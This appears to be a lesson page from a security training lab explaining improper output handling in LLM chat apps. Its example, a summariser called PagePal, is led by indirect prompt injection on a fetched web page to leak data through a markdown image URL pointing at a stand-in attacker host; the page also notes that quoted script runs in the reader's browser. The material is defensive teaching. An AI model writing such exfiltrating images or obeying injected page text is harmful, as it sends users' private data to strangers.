## In plain language

An assistant's answer is text. Most chat windows do not show that text exactly
as it is. They turn it into a piece of web page, so that headings look like
headings and pictures appear as pictures. The browser then does what browsers
do with any page: it loads the pictures and runs the scripts.

So if someone else can influence what the answer says, they can influence what
the reader's browser does. The assistant in this lab has no tools. It cannot
send email or call anything. It can only write an answer, and that turns out to
be enough to send the reader's private data to a stranger.

**Improper output handling** is an application trusting the model's output more
than it trusts the people who could have shaped that output. [R1] The fault is
in the application code that receives the answer, not in the model.

## How it works

This lab's application, PagePal, reads a web page for the reader:

1. Dana asks: "Summarize https://news.example/kettle-recall".
2. The app reads the page and pastes it into the prompt beside her request,
   the same retrieve-then-concatenate design as in L2.
3. The model writes an answer.
4. The app hands the answer to the chat window's renderer, which converts
   markdown to HTML, lets any HTML already in the text through, and puts the
   result in Dana's page.

Step 4 is the vulnerability. A browser does two things with that page without
asking anyone:

- **It loads images.** The markdown `![logo](https://attacker.invalid/p?d=...)`
  becomes an image element, and "The browser will automatically connect to the
  URL without user interaction to load the image." [R2] Whatever the address
  contains is delivered to the server it names. If the model can be made to
  put private data in that address, the data is gone. This is known as Markdown
  exfiltration: rendering "a Markdown image that leaks data encoded in the URL
  to an external server". [R3]
- **It runs script.** A `<script>` element, or an attribute such as
  `onerror="..."`, that arrives in the answer runs in Dana's chat window with
  everything that window can see and do.

The first needs the model's help, because only the model can copy the secret
into the address. That help is obtained by indirect injection, which you
practised in L2. The second needs no help at all. A summary repeats parts of
the page, so markup on the page arrives in the answer simply by being quoted.
The model was not hijacked; it was a conduit.

Nothing is rendered in this lab. The renderer is a simulation that parses the
answer and writes down what a browser would do: the image addresses it would
request and the script it would run. Read the panel "What the renderer would
do" after every answer.

## The trust boundary

The boundary is between **the model's output** and **the component that
consumes it**: here, the renderer and Dana's browser. The developer treated the
answer as their own content. It is not. An answer is assembled from everything
in the context, so it is only as trustworthy as the least trustworthy text the
model read, and in this app that includes a page written by a stranger.

Crossing the boundary lends the attacker the chat window's authority: its place
in Dana's browser, its access to what is on the page, and its ability to make
requests. The application would never insert a stranger's HTML into its own
page directly. Routing the same text through a model does not make it safe.

## Real-world impact

OWASP lists improper output handling as LLM05 in the 2025 edition of its Top 10
for LLM applications [R1], and MITRE ATLAS has a technique named "LLM Response
Rendering" [R5]. A 2023 write-up, "Bing Chat: Data Exfiltration Exploit
Explained", describes image markdown injection and contains the sentence quoted
above about the browser connecting without user interaction. [R2] The term
Markdown exfiltration and its definition are from [R3].

This lab shows the mechanism. It does not tell you how often a real model can
be made to write such an image: see the note on the Simulated Model on the home
page.
